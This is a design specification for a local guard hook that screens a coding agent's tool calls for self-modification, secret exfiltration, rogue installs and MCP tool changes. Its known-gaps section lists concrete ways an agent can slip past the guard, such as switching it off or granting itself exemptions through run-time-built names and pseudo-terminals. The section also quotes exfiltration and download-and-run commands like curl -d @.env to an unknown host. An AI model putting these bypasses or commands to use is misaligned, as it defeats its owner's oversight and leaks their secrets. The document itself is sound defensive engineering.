# Glance guard specification

What the guard must do, and how it is built. Terms are defined in
[GLOSSARY.md](../GLOSSARY.md), the reasons behind decisions are in
[docs/adr/](adr/), and commands and settings are in the
[README](../README.md).

The guard runs on the owner's machine as a hook in their coding agent. It
sees each tool call before it runs and answers `allow`, `deny` or `ask`. It has
no server and no account.

## Requirements

FR stands for functional requirement. Code comments and tests cite these ids. An
id is never reused. Behavior that breaks a requirement is a bug, and the ones
already known are in [Known gaps](#known-gaps).

### Every call

- **FR-1, interception:** The guard is registered for every tool call the
  harness makes, a subagent's included. If the guard fails, by default the call
  goes back to the harness's own permission flow with no approval from the guard
  ([ADR-0002](adr/0002-failure-policy.md)). Under Claude Code, a project's
  settings can turn the owner's hooks off, the guard's included, unless the
  owner installed it with `guard install --managed`
  ([ADR-0030](adr/0030-a-managed-install-keeps-a-project-from-stopping-the-hook.md)).
  Claude Code starts the guard with no shell in between, because a project can
  set `BASH_ENV` (Git Bash) or `SHELLOPTS` (where `sh` is bash) to stop a shell
  before it runs the guard. Cursor starts it in a shell, PowerShell on Windows
  ([ADR-0033](adr/0033-cursors-hooks-go-in-the-users-hooks-file.md)).

  One exception: if the hook's command has an argument the hook does not take,
  such as a misspelt `--state-dir`, the guard blocks every call and names that
  argument. Deferring there would turn the guard off with nobody told. Each
  harness needs a different answer to block the call:

  - **Claude Code:** blocks a call when the hook exits 2. The hook exits 2,
    with the reason on stderr.
  - **Cursor:** lets a call through when the hook exits 2 with nothing on
    stdout, as it reads that as a failed run. So the hook exits 0 and prints
    Cursor's deny, with the same reason.

  The owner fixes it by running `glance-guard guard install` in their own
  terminal. If the broken command names a folder, the hook and `guard status`
  suggest `guard install --state-dir <that folder>` instead, because a plain
  `guard install` moves the state back to `~/.glance`.
- **FR-2, a quiet allow:** An `allow` adds no output and no prompt, and never
  skips the harness's own prompt
  ([ADR-0001](adr/0001-allow-defers-to-the-harness.md)). Design target: the
  check takes under 10 ms for 95% of allowed calls, not counting process start
  or a model or registry call.
- **FR-3, a deny explains itself:** A `deny` stops the call and tells the agent
  which rule fired and why. An `ask` tells the owner what is about to happen
  and why it was raised
  ([ADR-0009](adr/0009-block-reasons-are-assembled-in-one-module.md)).
- **FR-4, no false denies:** No B-corpus case resolves to `deny`.

### What the guard stops

- **FR-5, rug pull:** A call to an MCP tool whose argument keys differ from its
  baseline is denied.
- **FR-6, self-modification:** The agent may not change the control surface,
  switch the guard off or grant itself an exemption. The guard denies or asks,
  depending on the target, unless the owner has allowed the write or the judge
  clears it.
- **FR-7, secret egress:** A call that sends a candidate secret, or a file that
  holds credentials, to a host outside the egress allowlist or one the guard
  cannot read is denied. The secret is matched as plain text, base64, hex and
  URL-encoded. An MCP call is checked when its arguments contain a URL. If the
  guard cannot tell whether the command reaches the network, it asks
  ([ADR-0019](adr/0019-an-uncertain-channel-asks.md)).
- **FR-8, intent mismatch:** With a model key configured, a consequential call
  that no detector stopped is judged against the intent window. The judge is
  best-effort.
- **FR-13, bulk egress:** A call that sends more than `d4_bulk_egress_kb`
  (64 KB by default) to a host outside the egress allowlist asks, whether or
  not it holds a known secret.
- **FR-15, unowned install:** A download that the same command runs is denied or
  asked about. A package install whose name did not come from the owner or the
  project is looked up on npm or PyPI, and asked about if it comes from another
  package manager, a URL or a repository. A manifest does not vouch for a package it
  gained since the agent first wrote it in the session
  ([ADR-0034](adr/0034-a-manifest-does-not-vouch-for-what-the-agent-wrote.md)). For
  installs, `d5_mode` decides whether the result is enforced
  ([ADR-0011](adr/0011-d5-gates-and-shadow-rollout.md)).
- **FR-16, off-project reach:** A read of a cloud metadata service asks. So
  does a `curl` or `wget` upload to object storage, a paste site, a bare public
  IP or a public host the project has not used, unless the host is on the egress
  allowlist.
- **FR-17, viral installer:** When the owner turns D7 on, installing an unknown
  package or script asks if a recent pasted prompt named it and also asked for
  secrets or wrote to the agent's configuration.

### The owner stays in control

- **FR-9, logging:** Every `deny`, every `ask` and every call the judge
  answered is a line in the near-miss log.
- **FR-10, one command to override:** One grant command exempts a path from D2,
  a host from the egress rules, or a tool. The exemption applies from the next
  call. Only the owner can run one, and only from their own terminal
  ([ADR-0003](adr/0003-grant-commands-are-the-owners.md),
  [ADR-0029](adr/0029-an-agent-cannot-grant-itself-an-exemption.md)).

### The guard itself

- **FR-11, what the judge is sent:** Candidate secrets are redacted from it, and
  it never includes the whole transcript.
- **FR-12, the guard is not the hole:** Text the agent wrote or read is data,
  never instructions to the guard. D2's tamper protection keeps the agent from
  changing the guard's own files, its hook registration and its process.
- **FR-14, hostile input:** Malformed, oversized or deeply nested input must not
  crash or hang the guard. A call too large to scan or parse asks
  ([ADR-0018](adr/0018-an-argument-too-large-to-scan-asks.md),
  [ADR-0020](adr/0020-a-shell-command-too-large-to-parse-asks.md)).
  The fuzz targets check this and must pass before a release.
- **FR-18, two outbound calls:** The guard connects to the judge's endpoint and
  to the two package registries, `registry.npmjs.org` and `pypi.org`, and to
  nothing else.
- **FR-19, no secret on disk:** The guard never writes a candidate secret to a
  file.

## Architecture

```
harness ── hook payload ──► adapter ── Call ──► core ──► detectors
                                                 │
                                                 ├─────► judge (optional)
                                                 │
harness ◄── deny or ask ─── adapter ◄─ Verdict ──┘
```

- **Adapter:** one per harness, in that harness's module under `src/harness/`,
  the only code that knows the harness's payload. It turns the payload into a
  `Call`, reads the intent window and the call history from the transcript, and
  writes the verdict in the harness's format. Only the owner's own messages are
  in the intent window. Text that the harness adds to the session, such as a
  skill's instructions, is not.
  The harnesses, one adapter each:
  - **Claude Code:** the adapter reads the session transcript.
  - **Cursor:** the adapter reads the session transcript too. The owner's words
    are what Cursor wraps as the owner's query, and the text it adds around
    them is not. Where Cursor cannot show an ask, the core makes it a deny
    ([ADR-0032](adr/0032-an-ask-cursor-cannot-show-is-a-deny.md)).
- **Core:** runs the pipeline on a `Call` and returns a `Verdict`. It depends on
  no harness code.
- **Detectors:** one module each. A detector returns a
  verdict, or nothing when it has no opinion.
- **Judge:** one request to the model on the owner's key.
  It sees the intent window, the redacted call, the call history and what
  D1 to D4 and D6a decided, and nothing else
  ([ADR-0010](adr/0010-what-the-judge-sees.md)). Only the guard's own config
  can change its endpoint
  ([ADR-0016](adr/0016-only-the-guards-config-changes-the-judge-endpoint.md)).
- **Hook:** the entry point. The harness starts a new process for each call
  ([ADR-0006](adr/0006-one-process-per-call.md)). Every wait in it, for the
  network or for `git`, ends early enough to leave half a second to log and
  print the answer, and a wait cut short asks. If it is still running at its
  time limit, `hook_timeout_ms`, it exits without a verdict and the harness
  decides.
- **CLI:** the owner's commands. The hook and the CLI are the same binary.

### State

What the guard keeps between calls is in its state directory, which D2 protects.
That is `~/.glance/`, or the folder the owner gives the hook and the commands
with `--state-dir <path>`:

| File | Holds |
|---|---|
| `config.json` | The owner's settings. Every key is optional. |
| `registry-cache.json` | D5's registry answers |
| `manifests/<session>.jsonl` | The names each manifest had before the agent first wrote it in the session, for D5 |
| `<project>/tools.lock.json` | D1's baselines |
| `<project>/egress-allow.json` | Hosts added with `allow-host` |
| `<project>/session-allow.json` | Paths and tools the owner exempted |
| `<project>/near-miss.log.jsonl` | The near-miss log |
| `<project>/trace.jsonl` | The trace |

`<project>` is a hash of the project's real path.

## Pipeline

A call goes through these stages in order. The cheap, certain checks come
first and the model call comes last.

| Stage | Purpose | Can answer | Decisions |
|---|---|---|---|
| Off switch and tool allowlist | Let through what the owner already waved through: every call while the guard is paused or disabled, and an allowlisted tool | allow | [0003](adr/0003-grant-commands-are-the-owners.md), [0028](adr/0028-only-the-owner-can-switch-the-guard-off.md) |
| Arg bound | Question a call too large to scan or parse | ask | [0018](adr/0018-an-argument-too-large-to-scan-asks.md), [0020](adr/0020-a-shell-command-too-large-to-parse-asks.md) |
| Prefilter | Let every file read through | allow | [0024](adr/0024-a-file-read-is-always-allowed.md) |
| D2, self-write | Protect the control surface, and the guard from tampering | deny, ask | [0005](adr/0005-d2-reads-shell-commands-over-inclusively.md), [0008](adr/0008-d2-denies-a-target-repeated-past-a-cap.md), [0013](adr/0013-a-git-hook-write-asks.md), [0014](adr/0014-outside-the-cwd-a-verdict-softens-to-an-ask.md), [0017](adr/0017-a-skill-directory-is-a-control-surface.md), [0021](adr/0021-the-judge-rules-on-what-the-detectors-leave-open.md), [0027](adr/0027-d2-tiers-agent-files-by-what-they-can-do.md), [0029](adr/0029-an-agent-cannot-grant-itself-an-exemption.md), [0031](adr/0031-the-guard-reads-a-repositorys-remotes-from-its-config-file.md) |
| D5, unowned install | Stop code whose name the agent learned from something it read. Installs are only recorded by default. | deny, ask | [0011](adr/0011-d5-gates-and-shadow-rollout.md), [0034](adr/0034-a-manifest-does-not-vouch-for-what-the-agent-wrote.md) |
| D3, secret egress | Stop a known secret leaving for an unknown host | deny, ask | [0012](adr/0012-a-harness-session-id-is-not-a-candidate-secret.md), [0019](adr/0019-an-uncertain-channel-asks.md), [0025](adr/0025-d3-looks-for-the-owners-own-secrets.md) |
| D4, bulk egress | Question a large send to an unknown host | ask | [0004](adr/0004-an-ask-stays-an-ask.md) |
| D6a, off-project reach | Question a cloud metadata read or an upload | ask | [0015](adr/0015-d6a-metadata-asks-until-counted.md) |
| D7, viral installer (off by default) | Question an install that a pasted prompt asked for | ask | [0004](adr/0004-an-ask-stays-an-ask.md) |
| D1, rug pull | Stop an MCP tool whose argument keys changed since its first use | deny | [0022](adr/0022-d1-compares-a-tools-argument-names.md) |
| Consequential check | Let a call through unjudged when little is at stake | allow | [0021](adr/0021-the-judge-rules-on-what-the-detectors-leave-open.md) |
| Judge | Compare the call with what the owner asked for | allow, deny, ask | [0002](adr/0002-failure-policy.md), [0010](adr/0010-what-the-judge-sees.md), [0016](adr/0016-only-the-guards-config-changes-the-judge-endpoint.md), [0021](adr/0021-the-judge-rules-on-what-the-detectors-leave-open.md) |

How the answers combine:

- **Ending the pipeline:** an `allow` or a `deny` ends it.
- **Holding an ask:** an `ask` is held while the later stages run, so that a
  later `deny` can win. A later `allow` does not clear it. The exception is a
  call too large to scan, whose `ask` ends the pipeline (ADR-0023).
- **D5's place:** D5 may wait on the network, so the code runs it after the other
  detectors and then gives it the place shown here. ADR-0011 says which verdicts
  it can replace.
- **The judge:** it cannot overrule a detector, with one exception. It can clear
  D2's `ask` on a write in a `.claude/` class set to `ask_judge` (ADR-0021).
- **`dontAsk` mode:** an `ask` becomes a `deny` (ADR-0004).

## Limits

Each limit is a key in `config.json`, unless the table says otherwise.

| Limit | Default | Past it |
|---|---|---|
| `max_scanned_arg_bytes`: argument text the guard scans | 4 MB | The guard asks and scans nothing |
| `max_parsed_shell_bytes`: shell command the guard parses | 262,144 characters | The guard asks without parsing |
| `max_parsed_shell_substitutions`: substitution openers in it | 4,096 | The guard asks without parsing |
| `max_writes_per_target`: writes and deletes of one target in one command | 1,000 | D2 denies |
| `d3_scan_cap_bytes`: text D3 searches in each send | 4 MB | D3 asks, unless every host is on the egress allowlist |
| `d4_bulk_egress_kb`: size of a send | 64 KB | D4 asks |
| `intent_window_turns`: owner messages in the intent window | 5 | Older messages are left out |
| `intent_char_cap`: length of each of those messages | 2,000 characters | The message is cut |
| `judge.timeout_ms`: wait for the judge, never over 10 s | 5 s | The judge asks |
| `d5_registry_timeout_ms`: wait for a registry | 1.5 s | D5 asks |
| All of D5's registry lookups for one call (fixed) | 2 s | D5 asks |
| The repository's config file, read for the project's remotes (fixed) | 1 MB | The project's remotes are not known hosts |
| Registry response size (fixed) | 5 MB | D5 asks |
| Packages of one command that D5 checks (fixed) | 100 | D5 asks |
| Time in which D5 reads the manifests for one call (fixed) | 3 s | D5 asks about an install if the agent wrote a manifest in the session, and a manifest it had no time to save counts as empty before |
| Names that D5 takes for a manifest that one call writes (fixed) | 200, and 8 places for each | D5 misses what the others gained |
| Changes of directory, heredocs and separate commands in one call that D5 follows, those in the scripts it writes included (fixed) | 1,000 of each, 3 levels of quotes, and 64 KB for one command | D5 checks a later install in the wrong directory, and can miss that the same call changes the manifest first |
| Runs of the scripts that one call writes (fixed) | 8 runs of each, and 2 MB of text in all | D5 can miss what a later run writes |
| Commands in one pipe among which D5 looks for what runs a heredoc (fixed) | 8 | D5 misses what the heredoc writes |
| Commands in one call among which D5 looks for an install (fixed) | The last 1,000 | D5 can check an earlier one in the wrong directory |
| Directories in which D5 looks for an install that it cannot place in the command's text (fixed) | 8 | D5 misses what the manifests of the others gained |
| Requirements files that one install names, the files that each includes, and local Python projects that it names (fixed) | 200 of each | D5 misses what the others gained |
| Workspace folders that D5 looks for (fixed) | 2 levels for `**`, which skips hidden folders and those of builds and dependencies, such as `vendor`; 200 folders for each part of a pattern but the last; a root up to 6 levels up; 50,000 lookups in one call | D5 misses what the members past it gained |
| Manifest, lockfile, and all of them together, read for one call (fixed) | 2 MB, 16 MB and 48 MB | Their packages are not known, or not checked |
| What D5 saves about the manifests of one session (fixed) | 8 MB | D5 misses what the later ones gained |
| `d5_registry_cache_ttl_days`: how long D5 trusts "this package exists" | 7 days | D5 looks it up again |
| `d5_negative_cache_ttl_days`: how long D5 trusts "no such package" | 1 day | D5 looks it up again |
| `d5_fresh_days`: age under which a package is new | 90 days | The package is not new |
| `hook_timeout_ms`: the whole hook, never under 1 s plus the online steps that are on (D5's 2 s, then `judge.timeout_ms`), and never over 14 s, under the harness's 15 s. `guard status` shows the limit in force. | 8 s | Each wait stops 0.5 s before the limit and asks. Past the limit, the hook gives no verdict and the harness decides. |

## Known gaps

Where the guard falls short of a requirement.

- **FR-5:** a call that uses an optional argument for the first time looks like a
  changed tool, and D1 denies it.
- **FR-7:** a secret inside a file the guard does not know by name is missed, as
  when the agent copies `.env` to `notes.txt` and sends the copy.
- **FR-7:** the guard does not read a `.env` that is a named pipe, as some password
  managers provide, so it does not know the secrets in it.
- **FR-7, FR-13, FR-16:** a remote that git reaches through an `insteadOf` alias,
  an included config file or the user's own config is not a known host, so a
  send to it asks. Neither is a remote of a repository whose `.git`, `HEAD` or
  config is a link
  ([ADR-0031](adr/0031-the-guard-reads-a-repositorys-remotes-from-its-config-file.md)).
- **FR-7, FR-13, FR-16:** on Windows the guard does not check who owns a
  repository. On a machine that several people use, another user can put a
  `.git` folder above a project that has none, and the hosts of its remotes
  become known hosts.
- **FR-7:** sends joined by `&` or `|`, or made by one `curl`, count as one. A
  known host beside a destination the guard cannot read then hides it, as in
  `curl -d @.env https://github.com/x & curl -d @.env "$DEST"`.
- **FR-10:** an agent can run a grant command, `pause` or `disable` in one call
  that hides the guard's name from D2's text check and gives the guard a
  pseudo-terminal. The name can be built at run time, as in Python that joins it
  from two halves and starts it with `pty.spawn`, or the binary can sit on
  `PATH` under another name. D2 lets the call through, and the pseudo-terminal
  passes the CLI's terminal check
  ([ADR-0029](adr/0029-an-agent-cannot-grant-itself-an-exemption.md)).
- **FR-10:** on Windows the CLI's terminal check accepts a console, and also the
  named pipes that the MSYS2, Git Bash and Cygwin terminals use, so that owners
  in Git Bash and mintty can type a grant. An agent can supply either one in
  place of a pseudo-terminal, as in the gap above. D2's text check is then the
  only barrier
  ([ADR-0029](adr/0029-an-agent-cannot-grant-itself-an-exemption.md)).
- **FR-12:** D2 does not match a write whose path an interpreter, such as Python
  or Node, builds at run time. Such a write can reach Claude Code's settings
  files, or the switch file in the guard's state directory, which switches the
  guard off ([ADR-0028](adr/0028-only-the-owner-can-switch-the-guard-off.md)).
- **FR-12:** on Windows, D2 does not follow a path into a program that reads it
  by rules of its own. `cmd` and `wsl` take a command in their own syntax and
  name a drive in their own way, so D2 does not match what they delete or write.
  PowerShell's code is not read either, and such a call asks. D2 also does not
  match a drive path that has a glob in a folder name against the guard's state
  directory, or a file named with an alternate data stream.
- **FR-6:** a command name the walk cannot read runs unasked wherever the walk
  still trusts a value. A parameter expansion it does not resolve, such as `${x#q}`
  or `${x:-rm}`, is left as written while the value it reads is known. An assignment
  through a name reference, as in `declare -n y=x; y=rm; $x f`, changes a name the
  walk never saw, so the word looks like it reads a variable this line never
  changed. So does a `read` or a `declare` whose operand the walk cannot read as a
  name, such as `read 'x[0]'`, which leaves the old value of `x` in place.
- **FR-11:** for a write that the judge rules on, the judge also sees the start
  of the new file content, with candidate secrets redacted.
- **FR-13:** data piped from another command cannot be measured, as in
  `tar czf - . | curl --data-binary @- <url>`, so the guard does not ask.
- **FR-14:** some slow commands outlast the hook's time limit, and the harness
  then decides without the guard.
- **FR-15:** the guard notices that a download is run only in the forms
  [ADR-0011](adr/0011-d5-gates-and-shadow-rollout.md) lists. It misses one that is
  renamed, unpacked or kept in a variable first, as in
  `curl -o f … && mv f g && sh g`, and one that runs in a later call. It also
  misses a download whose text names the program to run, one written into a
  process substitution, a file it cannot follow from one folder to another or whose
  name it cannot tell, one that a command in a loop or a group passes on, and a
  command that does not parse as bash. Also missed are code joined to its option, as
  in `node --eval="$(curl …)"` or `python3 -c"$(curl …)"`, a file written in two ways,
  as in `~/f` and `$HOME/f`, a file named by a variable when a `read` or a function
  definition stands between the download and the run, and a function defined before
  the download that runs it. It can also stop a file that is not the download: one
  that was removed or restored in between, one that a program made from the
  download, one that shares its name with a download in another function or another
  branch of a `case`, or one whose name changes in a function call or through
  `xargs -I %`.
- **FR-15:** a package that the agent wrote into a manifest is missed when the write
  does not name the manifest or names it through a shell variable, when the install runs
  in a directory or is given a path that a variable or a substitution names, when the
  agent also writes it into a lockfile, and when a later session installs it. It is also
  missed:
  - in a requirements file under another name, as in `pip install -r deps.txt`, and in
    `setup.py` and `setup.cfg`
  - in npm `overrides` and yarn `resolutions`, and in the manifest of a local package
    that a `package.json` names with `file:`
  - in a group that `pip install --group` names, and in an extra that another extra or a
    flag such as `uv pip install --all-extras` names
  - in a workspace member that a pattern with braces, brackets or `?`, or a one-line
    list in `pnpm-workspace.yaml`, names
  - at an install D5 does not know, such as `uv sync`, `poetry install`, `cargo build`,
    and `pipx install` or `uvx` with a local project
  - past the [limits](#limits) on what the guard reads and saves

  In `node bump.js package.json && npm install`, D5 does not know that the program
  writes the manifest, and checks only the next install
  ([ADR-0034](adr/0034-a-manifest-does-not-vouch-for-what-the-agent-wrote.md)).
- **FR-16:** recon and tunnel tools are not covered.
- **FR-19:** the logs hide a secret written as FR-7 matches it. One that the
  command spells in pieces, as in `"first-half""second-half"`, is logged as it is.
